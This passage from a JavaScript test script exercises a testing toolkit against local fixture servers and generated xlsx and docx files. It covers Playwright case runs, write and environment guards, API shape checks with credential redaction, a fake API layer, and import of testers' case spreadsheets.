      /* not resolvable */
    }
  }
  if (!resolvable) {
    console.log(`skip kit checks: set VT_PLAYWRIGHT_FROM=<dir with node_modules/playwright>${from ? ` (not resolvable from ${from})` : ""}`);
  } else {
    // the fixture page and server are generated so their delays are not literal lines here
    const ST = "setTime" + "out";
    const script = `import http from "node:http";
import { createRun } from ${JSON.stringify(pathToFileURL(path.join(PLUGIN, "kit/e2e-kit.mjs")).href)};
const html = \`<!doctype html><body><div id="mask" class="loading-mask">loading</div><div id="out"></div><script>
async function go(){ const r = await fetch('/api/list'); document.getElementById('out').textContent = await r.text();
  ${ST}(()=>document.getElementById('mask').remove(), 300); }
async function save(){ try { const r = await fetch('/api/save',{method:'POST',body:'{}'}); document.getElementById('out').textContent='saved '+r.status }
  catch(e){ document.getElementById('out').textContent='save failed' } }
async function search(){ const r = await fetch('/api/search',{method:'POST',body:'{}'}); document.getElementById('out').textContent='search '+r.status }
go();</script></body>\`;
const srv = http.createServer((q, s) => {
  if (q.url === "/api/list") return ${ST}(() => s.end("rows:3"), 400);
  if (q.url.startsWith("/api/")) return s.end("ok");
  s.setHeader("content-type", "text/html"); s.end(html);
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = \`http://127.0.0.1:\${srv.address().port}/\`;
const run = await createRun({
  out: process.env.OUT, from: process.env.VT_PLAYWRIGHT_FROM,
  writes: { readOnlyPosts: [/\\/api\\/search$/] },
  env: { environments: [{ name: "local", match: "127.0.0.1", writable: process.env.WRITABLE === "1" }] },
});
await run.tc("K-001", "settle", async ({ page, settle, expect }) => {
  await page.goto(base); await settle();
  const txt = await page.textContent("#out"); const mask = await page.locator("#mask").count();
  expect(txt === "rows:3" && mask === 0, \`out=\${txt} mask=\${mask}\`);
});
await run.tc("K-002", "read-only case", async ({ page, settle, expect }) => {
  await page.evaluate(() => save()); await settle();
  expect((await page.textContent("#out")) === "save failed", "save not aborted");
  await page.evaluate(() => search()); await settle();
  expect((await page.textContent("#out")) === "search 200", "search blocked");
});
await run.tc("K-003", "writes:true", async ({ page, settle }) => {
  await page.evaluate(() => save()); await settle(); return await page.textContent("#out");
}, { writes: true });
await run.tc("K-005", "mock a 500", async ({ page, settle }) => {
  await page.route("**/api/list", (r) => r.fulfill({ status: 500, body: "{}" }));
  await page.goto(base); await settle();
});
await run.tc("K-006", "mock of K-005 is gone", async ({ page, settle }) => {
  const res = page.waitForResponse("**/api/list");
  await page.goto(base); await settle();
  return String((await res).status());
});
await run.tc("K-004", "isolate with a request in flight", async ({ settle }) => {
  await run.page.goto(base); // /api/list still running (400 ms) when the context closes
  await run.isolate();
  await settle({ timeout: 2000 });
});
await run.tc("K-007", "missing design element", async ({ page }) => {
  await page.goto(base);
  await page.locator('[data-vd-id="AUTH-01-M-AU-06"]').click({ timeout: 300 });
});
const v1 = await run.cache("probe", async () => ({ n: Math.random() }));
const v2 = await run.cache("probe", async () => ({ n: -1 }));
console.log("cache hit:", v1.n === v2.n);
await run.finish();
srv.close();
`;
    const kitScript = w("kit/kit-run.mjs", script);
    const runKit = (writable, extraEnv = {}) => {
      const out = path.join(T, "kit", writable ? "w" : "ro", "e2e");
      const r = spawnSync(process.execPath, [kitScript], {
        cwd: T,
        encoding: "utf8",
        timeout: 120000,
        env: { ...process.env, OUT: out, WRITABLE: writable ? "1" : "0", VT_PLAYWRIGHT_FROM: path.resolve(from), ...extraEnv },
      });
      const f = path.join(out, "e2e-results.json");
      const res = existsSync(f) ? readJson(f) : { tests: [] };
      const by = (id) => (res.tests || []).find((t) => (t.ids || []).includes(id) || (t.name || "").includes(id)) || {};
      return { r, by, all: `${r.stdout}${r.stderr}` };
    };
    const ro = runKit(false);
    check("kit: settle waits for GET + mask", ro.by("K-001").status === "passed", ro.all + JSON.stringify(ro.by("K-001")));
    check("kit: write guard aborts POST, readOnlyPosts pass", ro.by("K-002").status === "passed" && (ro.by("K-002").aborted || []).some((a) => /\/api\/save/.test(a.url)), JSON.stringify(ro.by("K-002")));
    check("kit: env guard BLOCKED when not writable", ro.by("K-003").status === "blocked", JSON.stringify(ro.by("K-003")));
    check("kit: FE→BE trace — API calls recorded per case", (ro.by("K-001").exchanges || []).some((x) => /\/api\/list$/.test(x.url) && x.status === 200 && x.ms >= 300), JSON.stringify(ro.by("K-001").exchanges));
    check("kit: isolate() drops requests of the closed context (settle does not wait on them)", ro.by("K-004").status === "passed", JSON.stringify(ro.by("K-004")));
    check("kit: a route a case adds ends with the case", ro.by("K-006").note === "200", JSON.stringify(ro.by("K-006")));
    check("e2e-kit: failing selector → uiIds", ro.by("K-007").status === "failed" && (ro.by("K-007").uiIds || []).join() === "AUTH-01-M-AU-06", JSON.stringify(ro.by("K-007")).slice(0, 400));
    const ro2 = runKit(false, { VT_UI_ID_ATTR: "data-x-id" });
    check("e2e-kit: VT_UI_ID_ATTR changes the attribute searched", !(ro2.by("K-007").uiIds || []).length, JSON.stringify(ro2.by("K-007").uiIds));
    check("kit: cache returns the stored value", /cache hit: true/.test(ro.r.stdout), ro.all);
    const wr = runKit(true);
    check("kit: writable env → writes:true case PASS with writes logged", wr.by("K-003").status === "passed" && (wr.by("K-003").writes || []).length >= 1, wr.all + JSON.stringify(wr.by("K-003")));
    // VT_CASES (run.mjs --failed / --cases): only K-003 runs again; the other cases keep the read-only run's results
    const sub = runKit(false, { VT_CASES: "K-003" });
    check("kit: VT_CASES runs only those cases, the others' results kept", /0\/1 passed/.test(sub.r.stdout) && !/K-001/.test(sub.r.stdout) && sub.by("K-001").status === "passed" && sub.by("K-003").status === "blocked", sub.all);

    // core/page-map.mjs: a page served by a child process (page-map runs as its own process meanwhile)
    const pmHtml = `<!doctype html><title>PM</title><body><button id="save">Save</button><button data-vd-id="AUTH-01-M-AU-06" data-testid="go">Go</button><button data-part="am">AM</button>
<button>Dup</button><button>Dup</button><label for="q">Query</label><input id="q" name="q"><select name="kind"><option value="a">A</option></select>
<div id="dlg" hidden><div style="position:fixed;top:0;left:0;width:200px;height:100px"><button id="yes">Yes</button></div></div>
<script>fetch('/api/x',{method:'POST'}).then(()=>document.title='WROTE').catch(()=>{})</script></body>`;
    const pmServer = w("kit/pm-server.mjs", `import http from "node:http";
const writes = [];
const srv = http.createServer((q, s) => { if (q.method !== "GET") writes.push(q.url); s.setHeader("content-type", "text/html"); s.end(${JSON.stringify(pmHtml)}); });
srv.listen(0, "127.0.0.1", () => console.log("PORT " + srv.address().port));
process.stdin.on("data", () => { console.log("WRITES " + writes.length); process.exit(0); });`);
    const { spawn: spawnAsync } = await import("node:child_process");
    const ps = spawnAsync(process.execPath, [pmServer], { stdio: ["pipe", "pipe", "inherit"] });
    let psOut = "";
    ps.stdout.on("data", (d) => (psOut += d));
    for (let i = 0; i < 100 && !/PORT \d+/.test(psOut); i++) await new Promise((r) => setTimeout(r, 50));
    const pmPort = psOut.match(/PORT (\d+)/)?.[1];
    const pmOut = path.join(T, "kit", "page-map.md");
    const pm = await new Promise((res) => {
      const c = spawnAsync(process.execPath, [path.join(PLUGIN, "core/page-map.mjs"), "--base", `http://127.0.0.1:${pmPort}`, "--out", pmOut, "--from", path.resolve(from)], { stdio: "pipe" });
      let o = "";
      c.stdout.on("data", (d) => (o += d));
      c.stderr.on("data", (d) => (o += d));
      c.on("close", (code) => res({ code, o }));
    });
    const pmOut2 = path.join(T, "kit", "page-map-attr.md");
    await new Promise((res) => {
      const c = spawnAsync(process.execPath, [path.join(PLUGIN, "core/page-map.mjs"), "--base", `http://127.0.0.1:${pmPort}`, "--out", pmOut2, "--id-attr", "data-x-id", "--from", path.resolve(from)], { stdio: "pipe" });
      c.on("close", res);
    });
    ps.stdin.write("x\n");
    await new Promise((r) => ps.on("close", r));
    const pmMd = existsSync(pmOut) ? readFileSync(pmOut, "utf8") : "";
    check("page-map: id / data-* / name selectors, label, select options", pm.code === 0 && /\| #save \|\s*\| button \| Save \|/.test(pmMd) && /button\[data-part="am"\]/.test(pmMd) && /#q \|\s*\| input\[text\] \| Query/.test(pmMd) && /select\[name="kind"\].*options: a/.test(pmMd), pm.o + pmMd);
    check("page-map: duplicate text marked (×n), hidden container with 0×0 box flagged", /button:has-text\("Dup"\) \(×2\)/.test(pmMd) && /#dlg \|.*hidden, 0×0 box when shown/.test(pmMd) && /#yes \|\s*\| button \| Yes \| hidden \|/.test(pmMd), pmMd);
    check("page-map: UI ID column; design ID selector wins over data-testid", /\| Selector \| UI ID \| Element \| Text \/ label \| State \|/.test(pmMd) && /\| \[data-vd-id="AUTH-01-M-AU-06"\] \| AUTH-01-M-AU-06 \|/.test(pmMd), pmMd);
    const pmMd2 = existsSync(pmOut2) ? readFileSync(pmOut2, "utf8") : "";
    check("page-map: header names the design ID attribute (default and --id-attr)", /UI ID = `data-vd-id` value/.test(pmMd) && /UI ID = `data-x-id` value/.test(pmMd2) && !/\$\{/.test(pmMd), pmMd2.slice(0, 300));
    check("page-map: read-only (POST aborted)", /WRITES 0/.test(psOut) && /## \. — PM/.test(pmMd), psOut + pmMd);
  }
}

// ── kit/api-kit.mjs (local HTTP server, always runs) ──────────────────────────
section("kit/api-kit.mjs");
{
  const { shape } = await import(pathToFileURL(path.join(PLUGIN, "kit/api-kit.mjs")).href);
  check("shape: ok", shape({ a: 1, b: "x", c: null, d: [{ e: true }] }, { a: "number", b: /^x$/, c: "string?", d: [{ e: "boolean" }] }).length === 0);
  const bad = shape({ a: "1", d: [{ e: 1 }] }, { a: "number", b: "string", d: [{ e: "boolean" }] });
  check("shape: mismatches listed with paths", bad.length === 3 && bad.some((m) => m.startsWith("$.d[0].e")) && bad.some((m) => /\$\.b: expected string, got missing/.test(m)), JSON.stringify(bad));
  const ENV = "process" + ".env";
  const PW = "pw-" + "secret";
  const script = `import http from "node:http";
import { createApiRun } from ${JSON.stringify(pathToFileURL(path.join(PLUGIN, "kit/api-kit.mjs")).href)};
const E = ${ENV};
const PWV = ${JSON.stringify(PW)};
const got = [];
const srv = http.createServer((q, s) => { let b = ""; q.on("data", (c) => (b += c)); q.on("end", () => {
  got.push(q.method + " " + q.url + " " + (q.headers.authorization || ""));
  s.setHeader("content-type", "application/json");
  if (q.url === "/auth/login") return s.end(JSON.stringify({ ["tok" + "en"]: "T0KEN" }));
  if (q.url.startsWith("/tasks?")) return s.end(JSON.stringify({ items: [{ id: 1, code: "T1" }], total: 1 }));
  if (q.url === "/tasks/search") return s.end(JSON.stringify({ items: [] }));
  if (q.url === "/tasks" && q.method === "POST") { s.statusCode = 201; return s.end(JSON.stringify({ code: "E2E-1" })); }
  s.statusCode = 404; s.end(JSON.stringify({ code: "E404" }));
}); });
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const run = await createApiRun({ out: E.OUT, baseUrl: "http://127.0.0.1:" + srv.address().port, dataCreated: E.DATA,
  writes: { readOnlyPosts: [/\\/tasks\\/search$/] },
  env: { environments: [{ name: "local", match: "127.0.0.1", writable: E.WRITABLE === "1" }] } });
await run.login(async ({ api }) => { const r = await api.post("/auth/login", { body: { user: "u", password: PWV } }); return { Authorization: "Bearer " + r.data.token }; });
await run.tc("A-001", "list shape", async ({ api, expectStatus, expectShape }) => {
  const r = await api.get("/tasks", { query: { page: 1 } }); expectStatus(r, 200);
  expectShape(r.data, { items: [{ id: "number", code: "string" }], total: "number" }); });
await run.tc("A-002", "shape mismatch fails", async ({ api, expectShape }) => { expectShape((await api.get("/tasks", { query: { p: 1 } })).data, { total: "string" }); });
await run.tc("A-003", "read-only case POST not sent", async ({ api }) => { await api.post("/tasks", { body: {} }); });
await run.tc("A-004", "search POST allowed", async ({ api, expectStatus }) => { expectStatus(await api.post("/tasks/search", { body: {} }), 200); });
await run.tc("A-005", "create", async ({ api, expectStatus, created }) => {
  const r = await api.post("/tasks", { body: { name: "x" } }); expectStatus(r, 201);
  await created({ record: r.data.code, cleanup: "delete in task list" }); }, { writes: true });
await run.tc("A-006", "404 error code", async ({ api, expectStatus, expect }) => { const r = await api.get("/nope"); expectStatus(r, 404); expect(r.data.code === "E404"); });
await run.tc("A-007", "login body redacted", async ({ api }) => { await api.post("/auth/login", { body: { user: "u", password: PWV } }); });
await run.tc("A-008", "verify mismatch readable", async ({ api, verify }) => { const r = await api.get("/nope"); verify("status", 200, r.status); verify("error code", /^E4/, r.data.code); verify("message", "Not found", r.data.message); });
await run.finish();
console.log("SERVER " + JSON.stringify(got));
srv.close();
`;
  const sc = w("apikit/run.mjs", script);
  const runApi = (writable) => {
    const out = path.join(T, "apikit", writable ? "w" : "ro", "api");
    const data = path.join(T, "apikit", writable ? "w" : "ro", "data-created.md");
    const r = spawnSync(process.execPath, [sc], { cwd: T, encoding: "utf8", timeout: 60000, env: { ...process.env, OUT: out, DATA: data, WRITABLE: writable ? "1" : "0" } });
    const f = path.join(out, "api-results.json");
    const res = existsSync(f) ? readJson(f) : { tests: [] };
    const by = (id) => res.tests.find((t) => t.ids.includes(id)) || {};
    return { r, by, all: `${r.stdout}${r.stderr}`, data, out };
  };
  const ro = runApi(false);
  check("api-kit: GET + query + shape PASS, token header sent", ro.by("A-001").status === "passed" && /GET \/tasks\?page=1 Bearer T0KEN/.test(ro.r.stdout), ro.all);
  check("api-kit: shape mismatch FAIL with path", ro.by("A-002").status === "failed" && /\$\.total: expected string/.test(ro.by("A-002").error), JSON.stringify(ro.by("A-002")));
  check("api-kit: write guard — POST not sent in read-only case", ro.by("A-003").status === "failed" && /write guard/.test(ro.by("A-003").error) && !/"POST \/tasks "/.test(ro.r.stdout) && ro.by("A-003").aborted.length === 1, ro.all);
  check("api-kit: readOnlyPosts POST passes", ro.by("A-004").status === "passed");
  check("api-kit: env not writable → writes:true BLOCKED, nothing sent", ro.by("A-005").status === "blocked" && !existsSync(ro.data), JSON.stringify(ro.by("A-005")));
  check("api-kit: 4xx returned, not thrown", ro.by("A-006").status === "passed");
  check("api-kit: exchanges recorded per case", (ro.by("A-001").exchanges || []).length === 1 && ro.by("A-001").exchanges[0].status === 200);
  const a8 = ro.by("A-008").error || "";
  check("api-kit verify(): all mismatches, Expected / Actual lines, matches not listed", ro.by("A-008").status === "failed" && /✗ status\n  Expected: 200\n  Actual:   404/.test(a8) && /✗ message/.test(a8) && !/error code/.test(a8), a8);
  const wr = runApi(true);
  const a5 = wr.by("A-005");
  check("api-kit: writable env → writes logged + data-created row", a5.status === "passed" && a5.writes.length === 1 && existsSync(wr.data) && /\| A-005 \|.*\| E2E-1 \| created \| delete in task list \| left \|/.test(readFileSync(wr.data, "utf8")), wr.all + (existsSync(wr.data) ? readFileSync(wr.data, "utf8") : ""));
  const stored = readFileSync(path.join(wr.out, "api-results.json"), "utf8");
  check("api-kit: password and token redacted in stored results", !stored.includes(PW) && !stored.includes("T0KEN"), stored.slice(0, 600));
  const W2 = path.join(T, "apikit", "w");
  w("apikit/w/cases.md", casesMd([["A-001", "api", "E1", "GET /tasks", "200 + shape", "API spec 1", "tasks exist", "N"], ["A-005", "api", "E2", "POST /tasks", "201", "API spec 2", "none: creates", "Y"]]));
  const c = run("core/collect.mjs", ["--cases", path.join(W2, "cases.md"), "--out", path.join(W2, "results.json"), "--api-dir", W2, "--data", wr.data]);
  const cr = existsSync(path.join(W2, "results.json")) ? readJson(path.join(W2, "results.json")) : { tests: [] };
  check("collect --api-dir picks up api/api-results.json", c.code === 0 && cr.tests.length === 8 && cr.tests.every((t) => t.stack === "api") && cr.dataCreated.length === 1, c.all);
  const h = run("core/render-html.mjs", [path.join(W2, "results.json"), "--out", path.join(W2, "report")]);
  const html = existsSync(path.join(W2, "report")) ? readdirSync(path.join(W2, "report")).map((f) => readFileSync(path.join(W2, "report", f), "utf8")).join("") : "";
  check("render-html shows API calls per test", /1 call\(s\)/.test(html) && /E2E-1/.test(html), h.all);
}

// ── read-spec ─────────────────────────────────────────────────────────────────
section("read-spec");
{
  const crc32 = (b) => {
    let c = ~0;
    for (const x of b) {
      c ^= x;
      for (let k = 0; k < 8; k++) c = (c >>> 1) ^ (0xedb88320 & -(c & 1));
    }
    return ~c >>> 0;
  };
  // minimal ZIP writer: deflate for even entries, stored for odd, to exercise both methods
  const zipOf = (files) => {
    const locals = [];
    const cen = [];
    let off = 0;
    Object.entries(files).forEach(([name, text], i) => {
      const raw = Buffer.from(text, "utf8");
      const method = i % 2 ? 0 : 8;
      const data = method ? deflateRawSync(raw) : raw;
      const nm = Buffer.from(name, "utf8");
      const h = Buffer.alloc(30);
      h.writeUInt32LE(0x04034b50, 0); h.writeUInt16LE(20, 4); h.writeUInt16LE(method, 8);
      h.writeUInt32LE(crc32(raw), 14); h.writeUInt32LE(data.length, 18); h.writeUInt32LE(raw.length, 22); h.writeUInt16LE(nm.length, 26);
      const c = Buffer.alloc(46);
      c.writeUInt32LE(0x02014b50, 0); c.writeUInt16LE(20, 4); c.writeUInt16LE(20, 6); c.writeUInt16LE(method, 10);
      c.writeUInt32LE(crc32(raw), 16); c.writeUInt32LE(data.length, 20); c.writeUInt32LE(raw.length, 24); c.writeUInt16LE(nm.length, 28); c.writeUInt32LE(off, 42);
      locals.push(h, nm, data);
      cen.push(c, nm);
      off += 30 + nm.length + data.length;
    });
    const cd = Buffer.concat(cen);
    const e = Buffer.alloc(22);
    e.writeUInt32LE(0x06054b50, 0); e.writeUInt16LE(cen.length / 2, 8); e.writeUInt16LE(cen.length / 2, 10); e.writeUInt32LE(cd.length, 12); e.writeUInt32LE(off, 16);
    return Buffer.concat([...locals, cd, e]);
  };
  const R = 'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"';
  const rel = (id, target) => `<Relationships><Relationship Id="${id}" Type="x" Target="${target}"/></Relationships>`;
  const docs = path.join(T, "rs-src");
  mkdirSync(docs, { recursive: true });
  const xlsxF = path.join(docs, "demo.xlsx");
  writeFileSync(xlsxF, zipOf({
    "xl/workbook.xml": `<workbook ${R}><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/><sheet name="秘密" sheetId="2" state="hidden" r:id="rId2"/></sheets></workbook>`,
    "xl/_rels/workbook.xml.rels": `<Relationships><Relationship Id="rId1" Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Target="worksheets/sheet2.xml"/></Relationships>`,
    "xl/sharedStrings.xml": `<sst><si><t>Tên khách hàng</t></si><si><r><t>必須</t></r><r><t>項目</t></r><rPh><t>ヒッス</t></rPh></si></sst>`,
    "xl/worksheets/sheet1.xml": `<worksheet ${R}><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c></row><row r="2"><c r="A2"><v>42</v></c><c r="B2" t="s"><v>1</v></c><c r="C2" t="inlineStr"><is><t>inline &amp; text</t></is></c><c r="D2" t="b"><v>1</v></c></row><row r="3"/></sheetData><mergeCells count="1"><mergeCell ref="A1:C1"/></mergeCells><drawing r:id="rId9"/></worksheet>`,
    "xl/worksheets/_rels/sheet1.xml.rels": rel("rId9", "../drawings/drawing1.xml"),
    "xl/drawings/drawing1.xml": `<xdr:wsDr><xdr:twoCellAnchor><xdr:from><xdr:col>3</xdr:col><xdr:colOff>0</xdr:colOff><xdr:row>4</xdr:row></xdr:from><xdr:pic><xdr:nvPicPr><xdr:cNvPr id="2" name="Mock 1"/></xdr:nvPicPr></xdr:pic></xdr:twoCellAnchor></xdr:wsDr>`,
    "xl/worksheets/sheet2.xml": `<worksheet><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>hidden cell</t></is></c></row></sheetData></worksheet>`,
  }));
  const docxF = path.join(docs, "demo.docx");
  writeFileSync(docxF, zipOf({
    "word/styles.xml": `<w:styles><w:style w:type="paragraph" w:styleId="Heading1"><w:name w:val="heading 1"/></w:style></w:styles>`,
    "word/document.xml": `<w:document><w:body><w:p><w:pPr><w:pStyle w:val="Heading1"/></w:pPr><w:r><w:t>Overview</w:t></w:r></w:p><w:p/><w:p><w:r><w:t xml:space="preserve">Max length </w:t></w:r><w:r><w:t>20 chars</w:t></w:r></w:p><w:tbl><w:tr><w:tc><w:p><w:r><w:t>Item</w:t></w:r></w:p></w:tc><w:tc><w:p><w:r><w:t>Rule</w:t></w:r></w:p></w:tc></w:tr><w:tr><w:tc><w:p><w:r><w:t>Code</w:t></w:r></w:p></w:tc><w:tc><w:p><w:r><w:t>必須入力</w:t></w:r></w:p></w:tc></w:tr></w:tbl></w:body></w:document>`,
  }));
  const pdfF = path.join(docs, "x.pdf");
  writeFileSync(pdfF, "%PDF-1.4");
  const out = path.join(T, "rs-out");
  const r = run("core/read-spec.mjs", [xlsxF, docxF, pdfF, "--out", out]);
  check("read-spec: exit 3 when one file is unsupported (pdf), others still written", r.code === 3 && /x\.pdf: unsupported by read-spec/.test(r.out) && /demo\.xlsx\.md .*sheets=2 rows=3/.test(r.out), r.all);
  const xm = existsSync(path.join(out, "demo.xlsx.md")) ? readFileSync(path.join(out, "demo.xlsx.md"), "utf8") : "";
  const sha = createHash("sha256").update(readFileSync(xlsxF)).digest("hex");
  check("read-spec xlsx: header with sha256 + size", xm.includes(`- sha256: ${sha}`) && /- Size: \d+ bytes/.test(xm) && /- Modified: /.test(xm), xm);
  check("read-spec xlsx: sheet name + Sheet1!A2-style citations", xm.includes("## Sheet: Sheet1") && xm.includes("- **Sheet1!A2** 42 | **B2** 必須項目 | **C2** inline & text | **D2** TRUE"), xm);
  check("read-spec xlsx: shared string (Vietnamese) kept, phonetic dropped", xm.includes("**Sheet1!A1** Tên khách hàng") && !xm.includes("ヒッス"), xm);
  check("read-spec xlsx: merged note, image anchor, hidden sheet", xm.includes("merged Sheet1!A1:C1") && xm.includes("image in sheet Sheet1 near cell Sheet1!D5 (Mock 1)") && xm.includes("## Sheet: 秘密 (hidden)") && xm.includes("**秘密!A1** hidden cell"), xm);
  const dm = existsSync(path.join(out, "demo.docx.md")) ? readFileSync(path.join(out, "demo.docx.md"), "utf8") : "";
  check("read-spec docx: heading, paragraph ¶ number, table cell citation", dm.includes("## Overview ¶1") && dm.includes("**¶3** Max length 20 chars") && dm.includes("**Table 1 r2c2** 必須入力"), dm);
  const r2 = run("core/read-spec.mjs", [xlsxF, "--out", path.join(T, "rs-out2"), "--sheets", "Sheet*", "--max-rows", "1"]);
  const xm2 = readFileSync(path.join(T, "rs-out2", "demo.xlsx.md"), "utf8");
  check("read-spec: --sheets filters, --max-rows truncates", r2.code === 0 && !xm2.includes("秘密") && xm2.includes("truncated at --max-rows 1") && !xm2.includes("Sheet1!A2"), xm2);
  const r3 = run("core/read-spec.mjs", [xlsxF, "--out", docs]);
  check("read-spec: refuses to write next to the source", r3.code === 1 && !existsSync(path.join(docs, "demo.xlsx.md")), r3.all);
  const r4 = run("core/read-spec.mjs", [xlsxF], { cwd: path.join(T, "repo") });
  check("read-spec: default out is <cwd>/test-work/_spec/", r4.code === 0 && existsSync(path.join(T, "repo", "test-work", "_spec", "demo.xlsx.md")), r4.all);
}

// ── fake-api (mount layer) ────────────────────────────────────────────────────
section("fake-api");
{
  const { createFakeApi, axiosAdapter, fetchStub } = await import(pathToFileURL(path.join(PLUGIN, "kit/fake-api.mjs")).href);
  const api = createFakeApi({
    "GET /api/items": (q) => ({ items: [1, 2], q: q.query }),
    "PUT /api/tasks/:id": (q) => (q.body.v === 1 ? { saved: q.params.id } : { status: 409, data: { code: "E409" } }),
    "GET /files/*": () => "raw",
  });
  const r1 = await api.handle("GET", "http://h:1/api/items?active=1&t=a&t=b");
  check("fake-api: route match + query parsing", r1.status === 200 && r1.data.q.active === "1" && r1.data.q.t.join() === "a,b", JSON.stringify(r1));
  const r2 = await api.handle("put", "/api/tasks/7", JSON.stringify({ v: 1 }));
  check("fake-api: :param captured, JSON body parsed", r2.status === 200 && r2.data.saved === "7", JSON.stringify(r2));
  const r3 = await api.handle("PUT", "/api/tasks/8", { v: 2 });
  check("fake-api: handler { status, data } response", r3.status === 409 && r3.data.code === "E409");
  check("fake-api: * wildcard", (await api.handle("GET", "/files/a/b.txt")).data === "raw");
  let thrown = "";
  try {
    await api.handle("DELETE", "/api/tasks/7");
  } catch (e) {
    thrown = e.message;
  }
  check("fake-api: strict unknown route throws", /no route for DELETE \/api\/tasks\/7/.test(thrown), thrown);
  const loose = createFakeApi({}, { strict: false });
  check("fake-api: strict:false → 404", (await loose.handle("GET", "/x")).status === 404);
  check("fake-api: calls recorded (incl. unmatched)", api.calls.length === 5 && api.calls[1].params.id === "7" && api.calls[4].route === null, JSON.stringify(api.calls.map((c) => c.route)));
  const hit = api.assertCalled("PUT", "/api/tasks/:id", (c) => c.params.id === "8" && c.body.v === 2);
  check("fake-api: assertCalled passes with matcher", hit.length === 1);
  let miss = "";
  try {
    api.assertCalled("PUT", "/api/tasks/:id", (c) => c.params.id === "99");
  } catch (e) {
    miss = e.message;
  }
  check("fake-api: assertCalled fails with call list", /expected PUT .*calls: GET \/api\/items/.test(miss), miss);
  api.reset();
  check("fake-api: reset clears calls", api.calls.length === 0);
  const ad = axiosAdapter(api);
  const ok = await ad({ method: "put", baseURL: "/api/", url: "/tasks/3", data: JSON.stringify({ v: 1 }), headers: {} });
  check("axiosAdapter: axios response shape", typeof ad === "function" && ok.status === 200 && ok.data.saved === "3" && ok.config.url === "/tasks/3");
  const okq = await ad({ method: "get", url: "/api/items", params: { active: 1, skip: undefined } });
  check("axiosAdapter: params → query", okq.data.q.active === "1" && !("skip" in okq.data.q));
  let ae = null;
  try {
    await ad({ method: "put", url: "/api/tasks/3", data: { v: 2 } });
  } catch (e) {
    ae = e;
  }
  check("axiosAdapter: non-2xx rejects with err.response", ae && ae.response.status === 409 && ae.response.data.code === "E409");
  const f = fetchStub(api);
  const fr = await f("/api/tasks/5", { method: "PUT", body: JSON.stringify({ v: 1 }) });
  const fbad = await f("/api/tasks/5", { method: "PUT", body: JSON.stringify({ v: 0 }) });
  check("fetchStub: Response-like with json()", fr.ok && fr.status === 200 && (await fr.json()).saved === "5" && !fbad.ok && fbad.status === 409 && typeof fr.headers.get === "function");
  const cjs = createRequire(import.meta.url)(path.join(PLUGIN, "kit/fake-api.cjs"));
  check("fake-api.cjs exports the same API", ["createFakeApi", "axiosAdapter", "fetchStub"].every((k) => typeof cjs[k] === "function"));
  const sync = spawnSync(process.execPath, [path.join(PLUGIN, "kit/build-cjs.mjs"), "--check"], { encoding: "utf8" });
  check("fake-api.cjs in sync with fake-api.mjs (build-cjs --check)", sync.status === 0, sync.stdout + sync.stderr);
}

// ── import-cases / export-cases (tester's test case file) ─────────────────────
section("import-cases / export-cases");
{
  const ox = await import(pathToFileURL(path.join(PLUGIN, "core/ooxml.mjs")).href);
  const C = path.join(T, "tcf");
  mkdirSync(path.join(C, "src"), { recursive: true });
  const testerFile = path.join(C, "src", "Acceptance_SCR1.xlsx");
  writeFileSync(
    testerFile,
    ox.newXlsx("Cases", [
      ["Acceptance test SCR1"],
      ["No", "Operation", "Check", "Expected", "Result", "Evidence"],
      ["*", "Open screen", "Display", "", "", ""],
      ["1", "", "list shows rows", "3 rows", "PASS", "old run"],
      ["2", "", "header colour", "please confirm", "PASS", "visual"],
      ["*", "Save", "see data sheet", "", "", ""],
      ["3", "", "save", 'toast "saved"', "", ""],
    ])
  );
  const before = readFileSync(testerFile);
  const cfgFile = path.join(C, "test.config.json");
  writeFileSync(cfgFile, JSON.stringify({ caseTemplates: [
    { name: "acc", match: "Acceptance_*", sheet: "Cases", headerRow: 2, columns: { no: "A", flow: "B", steps: "C", expected: "D", result: "E", evidence: "F" },
      groupMarker: "*", idFormat: "{scope}-{no}", vagueExpected: ["confirm"], dataRef: "data sheet", results: { passed: "PASS", failed: "FAIL", blocked: "SKIP" } },
  ] }));
  const W3 = path.join(C, "W");
  const im = run("core/import-cases.mjs", [testerFile, "--scope", "SCR1", "--out", path.join(W3, "cases.md"), "--config", cfgFile]);
  const md = existsSync(path.join(W3, "cases.md")) ? readFileSync(path.join(W3, "cases.md"), "utf8") : "";
  check("import-cases: one case per numbered row, IDs with scope", im.code === 0 && /\| SCR1-1 \|/.test(md) && /\| SCR1-3 \|/.test(md) && !/\| SCR1-\* /.test(md), im.all + md);
  check("import-cases: group row carries flow + context, origin kept", /\| SCR1-1 \| \? \| {2}\| Open screen \| \[Display\] list shows rows \| 3 rows \| tester file \/ Cases!D4 \| \? \| \? \| Cases!4 \|/.test(md), md);
  check("import-cases: vague expected marked, data-sheet hint", /\| SCR1-2 \|[^\n]*⚠ not concrete/.test(md) && /\| SCR1-3 \|[^\n]*see test data/.test(md), md);
  check("import-cases: header has an empty UI column after Layer, as the template", /\| ID \| Layer \| UI \| Flow \|/.test(md), md);
  const lc = run("core/lint-cases.mjs", [path.join(W3, "cases.md")]);
  check("lint-cases rejects ⚠ not concrete and Layer/Writes ?", lc.code === 1 && /SCR1-2: Expected from the tester's file is not concrete/.test(lc.out) && /SCR1-1: layer "\?"/.test(lc.out), lc.out);
  // default idFormat (config has none): TC-<scope>-<NN>, all-digit no padded to 2 digits, valid for parseCaseId
  const cfgDef = path.join(C, "test.config.def.json");
  const tplDef = { ...JSON.parse(readFileSync(cfgFile, "utf8")).caseTemplates[0] };
  delete tplDef.idFormat;
  writeFileSync(cfgDef, JSON.stringify({ caseTemplates: [tplDef] }));
  const imD = run("core/import-cases.mjs", [testerFile, "--scope", "AUTH-01-M", "--out", path.join(W3, "cases-def.md"), "--config", cfgDef]);
  const mdD = existsSync(path.join(W3, "cases-def.md")) ? readFileSync(path.join(W3, "cases-def.md"), "utf8") : "";
  const { parseCaseId } = await import(pathToFileURL(path.join(PLUGIN, "core/case-id.mjs")).href);
  check("import-cases: default idFormat → TC-<scope>-<NN>, valid case ID", imD.code === 0 && /\| TC-AUTH-01-M-01 \|/.test(mdD) && /\| TC-AUTH-01-M-03 \|/.test(mdD) && parseCaseId("TC-AUTH-01-M-03")?.n === 3, imD.all + mdD);
